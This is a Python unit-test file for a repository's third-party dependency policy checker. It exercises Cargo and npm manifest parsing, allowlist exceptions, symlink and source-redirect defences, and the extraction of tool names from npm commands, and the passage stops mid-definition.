from __future__ import annotations

import contextlib
import io
import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from collections.abc import Mapping
from pathlib import Path
from typing import ClassVar

SCRIPTS_DIR = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(SCRIPTS_DIR))

import third_party_dependency_policy as policy  # noqa: E402


class CargoManifestTests(unittest.TestCase):
    def test_collects_normal_dev_build_workspace_and_target_dependencies(self) -> None:
        manifest = """
[dependencies]
serde = "1"
renamed-json = { package = "serde_json", version = "1" }
local-core = { path = "../local-core" }
shared = { workspace = true }

[dev-dependencies]
tempfile = "3"

[build-dependencies]
cc = { git = "https://example.invalid/cc" }

[workspace.dependencies]
shared = "2"

[target.'cfg(windows)'.dependencies]
windows = "0.62"

[target.'cfg(unix)'.build-dependencies]
libc = "0.2"
"""
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            path = root / "package" / "Cargo.toml"
            local_manifest = root / "local-core" / "Cargo.toml"
            path.parent.mkdir()
            local_manifest.parent.mkdir()
            local_manifest.write_text(
                "[package]\nname = 'local-core'\n", encoding="utf-8"
            )
            path.write_text(manifest, encoding="utf-8")

            self.assertEqual(
                policy.manifest_dependency_names(
                    path,
                    root,
                    {path.resolve(), local_manifest.resolve()},
                ),
                {"cc", "libc", "serde", "serde_json", "shared", "tempfile", "windows"},
            )

    def test_rejects_an_invalid_dependency_declaration(self) -> None:
        with self.assertRaisesRegex(policy.PolicyError, "unsupported declaration"):
            policy.third_party_name("broken", 42)

    def test_untracked_or_outside_path_dependencies_are_not_trusted(self) -> None:
        root = Path("/repo").resolve()
        manifest = root / "package" / "Cargo.toml"
        tracked = {manifest}

        self.assertEqual(
            policy.third_party_name(
                "outside",
                {"path": "../../../outside"},
                manifest_path=manifest,
                repository_root=root,
                tracked_manifests=tracked,
            ),
            "outside",
        )
        self.assertEqual(
            policy.third_party_name(
                "vendored",
                {"path": "../vendor"},
                manifest_path=manifest,
                repository_root=root,
                tracked_manifests=tracked,
            ),
            "vendored",
        )

    def test_reads_a_sparse_manifest_from_the_git_index(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            path = root / "Cargo.toml"
            path.write_text('[dependencies]\nserde = "1"\n', encoding="utf-8")
            subprocess.run(["git", "add", "Cargo.toml"], cwd=root, check=True)
            path.unlink()

            self.assertEqual(
                policy.manifest_dependency_names(path, root, {path.resolve()}),
                {"serde"},
            )

    def test_sparse_inventory_discovers_an_absent_nested_manifest(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            path = root / "nested" / "Cargo.toml"
            path.parent.mkdir()
            path.write_text('[dependencies]\nserde = "1"\n', encoding="utf-8")
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            path.unlink()

            manifests = policy.git_cargo_manifests(root)
            inventory = policy.build_inventory(root, manifests)

            self.assertEqual(manifests, [path])
            self.assertEqual(inventory, {"serde": ["nested/Cargo.toml"]})


class CargoTestOnlyExceptionTests(unittest.TestCase):
    """B06 "Reviewed test-only exceptions", end to end through ``main``."""

    ALLOWLIST = "rust-allowlist.json"
    ENTRY: ClassVar[dict[str, object]] = {
        "reason": "test oracle",
        "approved_by": "repository owner",
        "scope": "test-only",
        "allowed_in": {
            "library/Cargo.toml": ["dev", "normal", "build"],
            "harness/Cargo.toml": ["dev", "normal", "build"],
        },
    }
    HARNESS = '[package]\nname = "harness"\npublish = false\n'
    LIBRARY = '[package]\nname = "library"\n'
    USES = '[dependencies]\noracle = "1"\n'

    def setUp(self) -> None:
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.root = Path(directory.name).resolve()
        self.git("init", "-q")
        self.write("library/Cargo.toml", self.LIBRARY)
        self.write("harness/Cargo.toml", self.HARNESS)
        self.write_allowlist([])
        self.commit()

    def git(self, *arguments: str) -> None:
        subprocess.run(
            ["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid"]
            + ["-c", "commit.gpgsign=false", *arguments],
            cwd=self.root,
            check=True,
            capture_output=True,
        )

    def write(self, relative: str, text: str) -> None:
        path = self.root / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")

    def write_allowlist(
        self,
        names: list[str],
        exceptions: object = None,
        **extra: object,
    ) -> None:
        document: dict[str, object] = {
            "schema_version": 1,
            "ecosystem": "cargo",
            "allowed_dependency_names": names,
            **extra,
        }
        if exceptions is not None:
            document["test_only_exceptions"] = exceptions
        self.write(self.ALLOWLIST, json.dumps(document))

    def commit(self) -> None:
        self.git("add", "-A")
        self.git("commit", "-qm", "fixture")

    def check(self) -> tuple[int, str]:
        self.git("add", "-A")
        output = io.StringIO()
        with contextlib.redirect_stdout(output), contextlib.redirect_stderr(output):
            status = policy.main(
                ["check", "--root", str(self.root), "--base-ref", "HEAD"]
                + ["--allowlist", str(self.root / self.ALLOWLIST)]
            )
        return status, output.getvalue()

    def approve(self) -> None:
        self.write_allowlist(["oracle"], {"oracle": self.ENTRY})

    def assert_passes(self) -> None:
        status, output = self.check()
        self.assertEqual(status, 0, output)

    def assert_fails(self, *fragments: str) -> None:
        status, output = self.check()
        self.assertEqual(status, 1, output)
        for fragment in fragments:
            self.assertIn(fragment, output)

    def test_dev_dependency_of_a_publishable_crate_passes(self) -> None:
        self.approve()
        self.write(
            "library/Cargo.toml",
            self.LIBRARY + '[dev-dependencies]\noracle = "1"\n'
            "[target.'cfg(unix)'.dev-dependencies]\noracle = \"1\"\n",
        )
        self.assert_passes()

    def test_any_table_of_an_unreached_unpublished_crate_passes(self) -> None:
        self.approve()
        self.write(
            "harness/Cargo.toml",
            self.HARNESS + self.USES + '[build-dependencies]\noracle = "1"\n',
        )
        self.assert_passes()

    def test_normal_build_target_and_renamed_uses_by_a_library_fail(self) -> None:
        self.approve()
        for table, declaration in (
            ("dependencies", 'oracle = "1"'),
            ("build-dependencies", 'oracle = "1"'),
            ("target.'cfg(unix)'.dependencies", 'oracle = "1"'),
            ("dependencies", 'alias = { package = "oracle", version = "1" }'),
            ("dependencies", 'oracle = { version = "1", optional = true }'),
        ):
            with self.subTest(table=table, declaration=declaration):
                self.write(
                    "library/Cargo.toml",
                    f"{self.LIBRARY}[{table}]\n{declaration}\n",
                )
                self.assert_fails(
                    "library/Cargo.toml: takes test-only crate oracle",
                    "which ships",
                )

    def test_publish_must_be_literally_false(self) -> None:
        self.approve()
        for publish in ("", "publish = true\n", "publish = []\n",
                        "publish.workspace = true\n"):
            with self.subTest(publish=publish):
                self.write("library/Cargo.toml", self.LIBRARY + publish + self.USES)
                self.assert_fails("which ships")

    def test_publishable_crate_reaching_through_path_dependencies_fails(self) -> None:
        self.write("middle/Cargo.toml", self.HARNESS)
        allowed_in = {
            "harness/Cargo.toml": ["normal"],
            "middle/Cargo.toml": ["normal"],
        }
        self.write_allowlist(
            ["oracle"], {"oracle": {**self.ENTRY, "allowed_in": allowed_in}}
        )
        self.write("harness/Cargo.toml", self.HARNESS + self.USES)
        self.write(
            "middle/Cargo.toml",
            '[package]\nname = "middle"\npublish = false\n'
            '[dependencies]\nharness = { path = "../harness" }\n',
        )
        self.assert_passes()
        for table in ("dependencies", "build-dependencies",
                      "target.'cfg(unix)'.dependencies"):
            with self.subTest(table=table):
                self.write(
                    "library/Cargo.toml",
                    f'{self.LIBRARY}[{table}]\nmiddle = {{ path = "../middle" }}\n',
                )
                self.assert_fails(
                    "harness/Cargo.toml: takes test-only crate oracle",
                    "shipping crate library/Cargo.toml depends on",
                )

    def test_a_dev_dependency_edge_does_not_reach_a_crate(self) -> None:
        self.approve()
        self.write("harness/Cargo.toml", self.HARNESS + self.USES)
        self.write(
            "library/Cargo.toml",
            self.LIBRARY + '[dev-dependencies]\nharness = { path = "../harness" }\n',
        )
        self.assert_passes()

    def test_workspace_inherited_path_edge_is_followed(self) -> None:
        self.approve()
        self.write("harness/Cargo.toml", self.HARNESS + self.USES)
        self.write(
            "Cargo.toml",
            '[workspace]\n[workspace.dependencies]\nharness = { path = "harness" }\n',
        )
        self.write(
            "library/Cargo.toml",
            self.LIBRARY + "[dependencies]\nharness = { workspace = true }\n",
        )
        self.assert_fails("shipping crate library/Cargo.toml depends on")

    def test_blinding_constructs_fail(self) -> None:
        self.approve()
        self.write("library/Cargo.toml",
                   self.LIBRARY + '[dev-dependencies]\noracle = "1"\n')
        self.assert_passes()
        for relative, text, message in (
            ("Cargo.toml", '[workspace.dependencies]\noracle = "1"\n',
             "in [workspace.dependencies]"),
            ("Cargo.toml", '[patch.crates-io]\noracle = { path = "library" }\n',
             "[patch] redirects"),
            ("Cargo.toml", '[replace]\n', "[replace] redirects"),
            (".cargo/config.toml", 'paths = ["library"]\n', "redirects crate sources"),
            # Cargo reads these names on case-insensitive file systems
            # (macOS, Windows), so the check must find them on Linux too.
            (".cargo/Config.toml", 'paths = ["library"]\n', "redirects crate sources"),
            (".Cargo/config.toml", 'paths = ["library"]\n', "redirects crate sources"),
            ("sub/.CARGO/CONFIG", 'paths = ["library"]\n', "redirects crate sources"),
            ("old/Cargo.toml", self.LIBRARY + '[build_dependencies]\noracle = "1"\n',
             "legacy table build_dependencies"),
        ):
            with self.subTest(message=message):
                self.write(relative, text)
                self.assert_fails(message)
                (self.root / relative).unlink()

    def test_unpublished_native_libraries_ship(self) -> None:
        self.approve()
        for kind in ("cdylib", "dylib", "staticlib"):
            with self.subTest(kind=kind):
                self.write(
                    "harness/Cargo.toml",
                    f'{self.HARNESS}[lib]\ncrate-type = ["{kind}"]\n{self.USES}',
                )
                self.assert_fails("which ships")

    def test_an_excepted_name_must_come_from_the_registry(self) -> None:
        self.approve()
        self.write("shim/Cargo.toml", '[package]\nname = "oracle"\npublish = false\n')
        for source in (
            'path = "../shim", version = "1"',
            'git = "https://example.invalid/oracle"',
            'version = "1", registry = "other"',
            'version = "1", registry-index = "https://example.invalid/index"',
        ):
            for table in ("dependencies", "dev-dependencies"):
                with self.subTest(source=source, table=table):
                    self.write(
                        "harness/Cargo.toml",
                        f'{self.HARNESS}[{table}]\noracle = {{ {source} }}\n',
                    )
                    self.assert_fails("must come from crates.io")

    def test_any_tracked_symlink_fails(self) -> None:
        self.approve()
        self.write("harness/Cargo.toml", self.HARNESS + self.USES)
        self.assert_passes()
        (self.root / "link").symlink_to("harness", target_is_directory=True)
        self.assert_fails("link: tracked symlink")

    def test_a_path_through_a_link_outside_the_repository_fails(self) -> None:
        self.approve()
        self.write("harness/Cargo.toml", self.HARNESS + self.USES)
        outside = tempfile.TemporaryDirectory()
        self.addCleanup(outside.cleanup)
        base = Path(outside.name).resolve()
        (base / "real" / "deeper").mkdir(parents=True)
        (base / "link").symlink_to("real/deeper", target_is_directory=True)
        # Textually `link/..` is `base`; followed, it is `base/real`. So Cargo
        # sees the harness in the repository and resolve() sees nothing.
        climb = os.path.relpath(self.root, base)
        self.write(
            "library/Cargo.toml",
            f'{self.LIBRARY}[dependencies]\n'
            f'harness = {{ path = "{base}/link/../{climb}/harness" }}\n',
        )
        self.assert_fails("goes through a symlink")

    def grant(self, allowed_in: object) -> None:
        self.write_allowlist(
            ["oracle"], {"oracle": {**self.ENTRY, "allowed_in": allowed_in}}
        )

    def test_a_use_outside_allowed_in_fails(self) -> None:
        self.grant({"harness/Cargo.toml": ["normal"]})
        self.write("harness/Cargo.toml", self.HARNESS + self.USES)
        self.assert_passes()
        # Negative control: an otherwise test-only use in a crate not listed.
        for table in ("dependencies", "dev-dependencies"):
            with self.subTest(table=table):
                self.write(
                    "other/Cargo.toml",
                    f'{self.HARNESS}[{table}]\noracle = "1"\n',
                )
                self.assert_fails(
                    f"other/Cargo.toml: takes test-only crate oracle in [{table}]",
                    "allowed_in does not grant",
                )

    def test_dependents_of_a_harness_need_their_own_grant(self) -> None:
        self.grant({"harness/Cargo.toml": ["normal"]})
        self.write("harness/Cargo.toml", self.HARNESS + self.USES)
        edge = '[dependencies]\n{} = {{ path = "../{}" }}\n'
        self.write("tool/Cargo.toml", self.HARNESS + edge.format("h", "harness"))
        self.write("outer/Cargo.toml", self.HARNESS + edge.format("t", "tool"))
        self.assert_fails(
            "tool/Cargo.toml: links test-only crate oracle through harness",
            "outer/Cargo.toml: links test-only crate oracle through tool",
        )
        self.grant(
            {
                "harness/Cargo.toml": ["normal"],
                "tool/Cargo.toml": ["normal"],
                "outer/Cargo.toml": ["normal"],
            }
        )
        self.assert_passes()

    def test_a_dev_edge_into_a_harness_needs_no_grant(self) -> None:
        self.grant({"harness/Cargo.toml": ["normal"]})
        self.write("harness/Cargo.toml", self.HARNESS + self.USES)
        self.write(
            "library/Cargo.toml",
            self.LIBRARY + '[dev-dependencies]\nh = { path = "../harness" }\n',
        )
        self.assert_passes()

    def test_allowed_in_grants_one_kind_of_table(self) -> None:
        self.grant({"library/Cargo.toml": ["dev"]})
        self.write(
            "library/Cargo.toml",
            self.LIBRARY + '[dev-dependencies]\noracle = "1"\n',
        )
        self.assert_passes()
        for table in ("dependencies", "build-dependencies",
                      "target.'cfg(unix)'.dependencies"):
            with self.subTest(table=table):
                self.write(
                    "library/Cargo.toml", f'{self.LIBRARY}[{table}]\noracle = "1"\n'
                )
                self.assert_fails("allowed_in does not grant")
        self.grant({"harness/Cargo.toml": ["normal"]})
        (self.root / "library" / "Cargo.toml").write_text(self.LIBRARY, "utf-8")
        self.write(
            "harness/Cargo.toml", self.HARNESS + '[dev-dependencies]\noracle = "1"\n'
        )
        self.assert_fails("in [dev-dependencies], which its allowed_in")

    def test_allowed_in_never_lets_a_crate_ship_it(self) -> None:
        self.grant({"library/Cargo.toml": ["normal"]})
        self.write("library/Cargo.toml", self.LIBRARY + self.USES)
        self.assert_fails("which ships")

    def test_allowed_in_must_name_tracked_crates(self) -> None:
        self.write("virtual/Cargo.toml", "[workspace]\n")
        for listed in ("absent/Cargo.toml", "harness", "virtual/Cargo.toml"):
            with self.subTest(listed=listed):
                self.grant({listed: ["dev"]})
                self.assert_fails("which is not a tracked crate manifest")

    def test_unapproved_growth_still_fails(self) -> None:
        self.write("library/Cargo.toml",
                   self.LIBRARY + '[dev-dependencies]\noracle = "1"\nother = "1"\n')
        self.write_allowlist(["oracle", "other"], {"oracle": self.ENTRY})
        self.assert_fails("may only shrink:\n  other")
        self.write_allowlist(["oracle", "other"])
        self.assert_fails("may only shrink:\n  oracle\n  other")

    def test_malformed_exceptions_fail_closed(self) -> None:
        self.write("harness/Cargo.toml", self.HARNESS + self.USES)
        without_reason = {k: v for k, v in self.ENTRY.items() if k != "reason"}
        for exceptions in (
            [],
            "oracle",
            {"oracle": "yes"},
            {"oracle": without_reason},
            {"oracle": {**self.ENTRY, "extra": "x"}},
            {"oracle": {**self.ENTRY, "reason": "  "}},
            {"oracle": {**self.ENTRY, "approved_by": 1}},
            {"oracle": {**self.ENTRY, "scope": "runtime"}},
            {"oracle": {k: v for k, v in self.ENTRY.items() if k != "allowed_in"}},
            *(
                {"oracle": {**self.ENTRY, "allowed_in": allowed_in}}
                for allowed_in in (
                    {},
                    [],
                    ["harness/Cargo.toml"],
                    {"harness/Cargo.toml": []},
                    {"harness/Cargo.toml": "dev"},
                    {"harness/Cargo.toml": ["test"]},
                    {"harness/Cargo.toml": [1]},
                    {"harness/Cargo.toml": [["dev"]]},
                    {"harness/Cargo.toml": ["dev", "dev"]},
                )
            ),
            {"oracle": self.ENTRY, "absent": self.ENTRY},
        ):
            with self.subTest(exceptions=exceptions):
                self.write_allowlist(["oracle"], exceptions)
                self.assert_fails("test_only_exceptions")

    def test_unread_top_level_keys_fail(self) -> None:
        self.write_allowlist([], approval_reasons={})
        self.assert_fails("unknown keys: approval_reasons")

    def test_an_exception_cannot_be_dropped_while_its_name_stays(self) -> None:
        self.approve()
        self.write("harness/Cargo.toml", self.HARNESS + self.USES)
        self.commit()
        self.assert_passes()
        self.write_allowlist(["oracle"])
        self.assert_fails("only together with its allowlist name:\n  oracle")

    def test_shrinking_passes(self) -> None:
        self.approve()
        self.write("harness/Cargo.toml", self.HARNESS + self.USES)
        self.commit()
        (self.root / "harness" / "Cargo.toml").unlink()
        self.write_allowlist([])
        self.assert_passes()

    def test_other_ecosystems_do_not_accept_exceptions(self) -> None:
        with self.assertRaisesRegex(policy.PolicyError, "npm does not accept"):
            policy.validate_exceptions({"test_only_exceptions": {}}, "x", "npm")


class NpmManifestTests(unittest.TestCase):
    LOCAL_NAME = "@coding-adventures/rank-statistics"

    def write_locked_sibling_fixture(
        self,
        root: Path,
        *,
        alias: str | None = None,
        specifier: str = "0.1.0",
        dependency_table: str = "dependencies",
        target_name: str | None = None,
        target_version: str = "0.1.0",
        target_relative: str = "packages/rank-statistics",
        lock_root_name: str = "@coding-adventures/microbenchmark",
        lock_root_version: str = "0.1.0",
        lock_dependency: str | None = None,
        lock_target_name: str | None = None,
        lock_target_version: str | None = None,
        lockfile_version: object = 3,
        include_lockfile_version: bool = True,
        resolved: str = "../rank-statistics",
        link: bool = True,
        lock_tracked: bool = True,
        target_tracked: bool = True,
        extra_link_fields: Mapping[str, object] | None = None,
        symlink_escape: Path | None = None,
    ) -> Path:
        """Create an indexed package pair and a versioned sibling lock link."""

        dependency_name = alias or self.LOCAL_NAME
        local_target_name = target_name or self.LOCAL_NAME
        local_lock_target_name = lock_target_name or local_target_name
        local_lock_target_version = lock_target_version or target_version
        app = root / "packages" / "microbenchmark"
        target = root / target_relative
        app.mkdir(parents=True)
        target.mkdir(parents=True)

        if symlink_escape is not None:
            (root / "escape").symlink_to(symlink_escape, target_is_directory=True)
            resolved = "../../escape"

        app_document: dict[str, object] = {
            "name": "@coding-adventures/microbenchmark",
            "version": "0.1.0",
            dependency_table: {dependency_name: specifier, "typescript": "5.0.0"},
        }
        (app / "package.json").write_text(json.dumps(app_document), encoding="utf-8")
        (target / "package.json").write_text(
            json.dumps({"name": local_target_name, "version": target_version}),
            encoding="utf-8",
        )
        root_dependencies = {
            dependency_name: specifier if lock_dependency is None else lock_dependency,
            "typescript": "5.0.0",
        }
        link_entry: dict[str, object] = {"resolved": resolved, "link": link}
        if extra_link_fields:
            link_entry.update(extra_link_fields)
        lock: dict[str, object] = {
            "name": "@coding-adventures/microbenchmark",
            "version": "0.1.0",
            "requires": True,
            "packages": {
                "": {
                    "name": lock_root_name,
                    "version": lock_root_version,
                    dependency_table: root_dependencies,
                },
                f"node_modules/{dependency_name}": link_entry,
                resolved: {
                    "name": local_lock_target_name,
                    "version": local_lock_target_version,
                },
            },
        }
        if include_lockfile_version:
            lock["lockfileVersion"] = lockfile_version
        (app / "package-lock.json").write_text(json.dumps(lock), encoding="utf-8")

        subprocess.run(["git", "init", "-q"], cwd=root, check=True)
        tracked = ["packages/microbenchmark/package.json"]
        if lock_tracked:
            tracked.append("packages/microbenchmark/package-lock.json")
        if target_tracked:
            tracked.append((target / "package.json").relative_to(root).as_posix())
        subprocess.run(["git", "add", *tracked], cwd=root, check=True)
        return app / "package.json"

    def inventory_for_root(self, root: Path) -> dict[str, list[str]]:
        return policy.build_npm_inventory(root, policy.git_npm_manifests(root))

    def index_as_symlink(self, root: Path, path: Path) -> None:
        target_blob = (
            subprocess.run(
                ["git", "hash-object", "-w", "--stdin"],
                cwd=root,
                input=b"../outside-target",
                check=True,
                capture_output=True,
            )
            .stdout.decode()
            .strip()
        )
        subprocess.run(
            [
                "git",
                "update-index",
                "--add",
                "--cacheinfo",
                "120000",
                target_blob,
                path.relative_to(root).as_posix(),
            ],
            cwd=root,
            check=True,
        )

    def index_as_conflict(self, root: Path, path: Path) -> None:
        blob = (
            subprocess.run(
                ["git", "hash-object", str(path)],
                cwd=root,
                check=True,
                capture_output=True,
            )
            .stdout.decode()
            .strip()
        )
        subprocess.run(
            [
                "git",
                "update-index",
                "--force-remove",
                path.relative_to(root).as_posix(),
            ],
            cwd=root,
            check=True,
        )
        records = b"".join(
            f"100644 {blob} {stage}\t{path.relative_to(root).as_posix()}\n".encode()
            for stage in (1, 2, 3)
        )
        subprocess.run(
            ["git", "update-index", "--index-info"],
            cwd=root,
            input=records,
            check=True,
        )

    def test_collects_all_dependency_tables_and_normalizes_aliases(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            app = root / "app" / "package.json"
            local = root / "local" / "package.json"
            app.parent.mkdir()
            local.parent.mkdir()
            app.write_text(
                json.dumps(
                    {
                        "name": "app",
                        "dependencies": {
                            "local": "file:../local",
                            "renamed": "npm:actual-package@^1.0.0",
                        },
                        "devDependencies": {"typescript": "^5.0.0"},
                        "peerDependencies": {"scoped-alias": "npm:@scope/actual@2"},
                        "optionalDependencies": {"optional-tool": "3"},
                    }
                ),
                encoding="utf-8",
            )
            local.write_text(
                json.dumps({"name": "local", "dependencies": {}}),
                encoding="utf-8",
            )
            tracked = {app.resolve(), local.resolve()}

            self.assertEqual(
                policy.npm_manifest_dependency_names(
                    app,
                    root,
                    tracked,
                    {"app", "local"},
                ),
                {
                    "@scope/actual",
                    "actual-package",
                    "optional-tool",
                    "typescript",
                },
            )

    def test_only_tracked_in_repository_file_edges_are_local(self) -> None:
        root = Path("/repo").resolve()
        manifest = root / "app" / "package.json"

        self.assertEqual(
            policy.npm_third_party_name(
                "outside",
                "file:../../../outside",
                manifest_path=manifest,
                repository_root=root,
                tracked_manifests={manifest},
                local_package_names={"outside"},
            ),
            "outside",
        )
        self.assertEqual(
            policy.npm_third_party_name(
                "vendored",
                "file:../vendor",
                manifest_path=manifest,
                repository_root=root,
                tracked_manifests={manifest},
                local_package_names={"vendored"},
            ),
            "vendored",
        )

    def test_rejects_an_invalid_npm_specifier(self) -> None:
        with self.assertRaisesRegex(policy.PolicyError, "invalid npm specifier"):
            policy.npm_third_party_name(
                "broken",
                42,
                manifest_path=Path("/repo/app/package.json"),
                repository_root=Path("/repo"),
                tracked_manifests=set(),
                local_package_names=set(),
            )

    def test_rejects_duplicate_json_keys(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            path = root / "package.json"
            path.write_text(
                '{"dependencies":{"safe":"1","safe":"file:../safe"}}',
                encoding="utf-8",
            )

            with self.assertRaisesRegex(policy.PolicyError, "duplicate JSON key"):
                policy.npm_manifest_dependency_names(
                    path,
                    root,
                    {path.resolve()},
                    set(),
                )

    def test_sparse_inventory_discovers_an_absent_npm_manifest(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            path = root / "nested" / "package.json"
            path.parent.mkdir()
            path.write_text(
                json.dumps(
                    {
                        "name": "nested",
                        "devDependencies": {"typescript": "5"},
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            path.unlink()

            manifests = policy.git_npm_manifests(root)
            inventory = policy.build_npm_inventory(root, manifests)

            self.assertEqual(manifests, [path])
            self.assertEqual(inventory, {"typescript": ["nested/package.json"]})

    def test_verified_exact_sibling_lock_link_is_local_only(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            self.write_locked_sibling_fixture(root)

            inventory = self.inventory_for_root(root)

            self.assertEqual(
                inventory,
                {"typescript": ["packages/microbenchmark/package.json"]},
            )

    def test_ranges_aliases_and_wrong_identity_or_version_stay_external(self) -> None:
        cases = [
            {"specifier": "^0.1.0"},
            {"specifier": "0.1.0-01"},
            {"specifier": "0.1.0+build"},
            {"specifier": "npm:@coding-adventures/rank-statistics@0.1.0"},
            {"dependency_table": "devDependencies"},
            {"dependency_table": "peerDependencies"},
            {"dependency_table": "optionalDependencies"},
            {"lockfile_version": 1},
            {"lockfile_version": 2},
            {"lockfile_version": 99},
            {"lockfile_version": "3"},
            {"lockfile_version": True},
            {"include_lockfile_version": False},
            {"target_name": "@coding-adventures/other"},
            {"target_version": "0.1.1"},
            {"lock_target_name": "@coding-adventures/other"},
            {"lock_target_version": "0.1.1"},
            {"lock_root_name": "@coding-adventures/other"},
            {"lock_root_version": "0.1.1"},
            {"lock_dependency": "^0.1.0"},
            {"alias": "rank-statistics-alias"},
            {
                "target_relative": "elsewhere/rank-statistics",
                "resolved": "../../elsewhere/rank-statistics",
            },
        ]
        for changes in cases:
            with (
                self.subTest(changes=changes),
                tempfile.TemporaryDirectory() as directory,
            ):
                root = Path(directory)
                self.write_locked_sibling_fixture(root, **changes)

                inventory = self.inventory_for_root(root)

                dependency_name = changes.get("alias", self.LOCAL_NAME)
                specifier = changes.get("specifier", "0.1.0")
                self.assertIn(
                    policy.npm_alias_target(specifier) or dependency_name,
                    inventory,
                )
                self.assertIn("typescript", inventory)

    def test_missing_untracked_remote_and_malformed_links_stay_external(self) -> None:
        cases = [
            {"lock_tracked": False},
            {"target_tracked": False},
            {"link": False},
            {
                "resolved": "https://registry.npmjs.org/rank-statistics/-/rank-statistics-0.1.0.tgz"
            },
            {"resolved": "../rank-statistics/.."},
            {"resolved": "../../../../outside-package"},
            {"extra_link_fields": {"integrity": "sha512-not-a-link-field"}},
        ]
        for changes in cases:
            with (
                self.subTest(changes=changes),
                tempfile.TemporaryDirectory() as directory,
            ):
                root = Path(directory)
                self.write_locked_sibling_fixture(root, **changes)

                inventory = self.inventory_for_root(root)

                self.assertIn(self.LOCAL_NAME, inventory)

    def test_shrinkwrap_disables_package_lock_evidence_when_tracked_or_present(
        self,
    ) -> None:
        for state in ("tracked", "sparse", "untracked"):
            with (
                self.subTest(state=state),
                tempfile.TemporaryDirectory() as directory,
            ):
                root = Path(directory)
                manifest = self.write_locked_sibling_fixture(root)
                shrinkwrap = manifest.with_name("npm-shrinkwrap.json")
                shrinkwrap.write_text("{}\n", encoding="utf-8")
                if state != "untracked":
                    subprocess.run(
                        ["git", "add", shrinkwrap.relative_to(root).as_posix()],
                        cwd=root,
                        check=True,
                    )
                if state == "sparse":
                    shrinkwrap.unlink()

                inventory = self.inventory_for_root(root)

                self.assertIn(self.LOCAL_NAME, inventory)

    def test_untracked_dangling_shrinkwrap_symlink_disables_evidence(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            manifest = self.write_locked_sibling_fixture(root)
            shrinkwrap = manifest.with_name("npm-shrinkwrap.json")
            try:
                shrinkwrap.symlink_to("missing-shrinkwrap.json")
            except OSError as error:
                self.skipTest(f"file symlink unavailable: {error}")

            inventory = self.inventory_for_root(root)

            self.assertIn(self.LOCAL_NAME, inventory)

    def test_symlink_package_lock_is_not_link_evidence(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            manifest = self.write_locked_sibling_fixture(root)
            lock = manifest.with_name("package-lock.json")
            lock_target = manifest.with_name("lock-target.json")
            lock.replace(lock_target)
            try:
                lock.symlink_to(lock_target.name)
            except OSError as error:
                self.skipTest(f"file symlink unavailable: {error}")
            subprocess.run(
                ["git", "add", "-A"], cwd=root, check=True, capture_output=True
            )

            inventory = self.inventory_for_root(root)

            self.assertIn(self.LOCAL_NAME, inventory)

    def test_lock_link_cannot_escape_repository_through_a_symlink(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            outer = Path(temporary)
            root = outer / "repo"
            outside = outer / "outside"
            root.mkdir()
            outside.mkdir()
            (outside / "package.json").write_text(
                json.dumps({"name": self.LOCAL_NAME, "version": "0.1.0"}),
                encoding="utf-8",
            )
            try:
                self.write_locked_sibling_fixture(
                    root, symlink_escape=outside, target_tracked=False
                )
            except OSError as error:
                self.skipTest(f"directory symlink unavailable: {error}")

            inventory = self.inventory_for_root(root)

            self.assertIn(self.LOCAL_NAME, inventory)

    def test_duplicate_keys_in_package_lock_fail_closed(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            manifest = self.write_locked_sibling_fixture(root)
            lock_path = manifest.with_name("package-lock.json")
            lock_path.write_text(
                lock_path.read_text(encoding="utf-8").replace(
                    '"link": true', '"link": true, "link": false'
                ),
                encoding="utf-8",
            )

            with self.assertRaisesRegex(policy.PolicyError, "duplicate JSON key"):
                self.inventory_for_root(root)

    def test_symlink_index_modes_do_not_earn_local_exemption(self) -> None:
        for symlink_path in ("lock", "target", "manifest"):
            with (
                self.subTest(symlink_path=symlink_path),
                tempfile.TemporaryDirectory() as directory,
            ):
                root = Path(directory)
                manifest = self.write_locked_sibling_fixture(root)
                indexed_path = (
                    manifest.with_name("package-lock.json")
                    if symlink_path == "lock"
                    else (
                        root / "packages" / "rank-statistics" / "package.json"
                        if symlink_path == "target"
                        else manifest
                    )
                )
                self.index_as_symlink(root, indexed_path)

                inventory = self.inventory_for_root(root)

                self.assertIn(self.LOCAL_NAME, inventory)

    def test_unmerged_index_stages_do_not_earn_local_exemption(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            manifest = self.write_locked_sibling_fixture(root)
            self.index_as_conflict(root, manifest.with_name("package-lock.json"))

            inventory = self.inventory_for_root(root)

            self.assertIn(self.LOCAL_NAME, inventory)


class NpmToolTests(unittest.TestCase):
    def test_collects_npx_exec_and_named_install_tools(self) -> None:
        commands = """
npx --prefix tools tsx scripts/build.ts && npx --yes @vscode/vsce package
npm exec --package=typescript -- tsc -p .
npm install --global npm@11.13.0 jest@29
npm install --silent 2>/dev/null
if sudo env CI=1 npm add alias@npm:actual-tool@3; then (npx wrapped-tool); fi
echo "npm install imaginary-package"
# Error: npm install imaginary-package
# note; npx imaginary-package
cmd = "npx vitest run"
"""

        self.assertEqual(
            policy.npm_tool_names(commands),
            {
                "@vscode/vsce",
                "actual-tool",
                "jest",
                "npm",
                "tsx",
                "typescript",
                "vitest",
                "wrapped-tool",
            },
        )

    def test_normalizes_scoped_and_unscoped_versions(self) -> None:
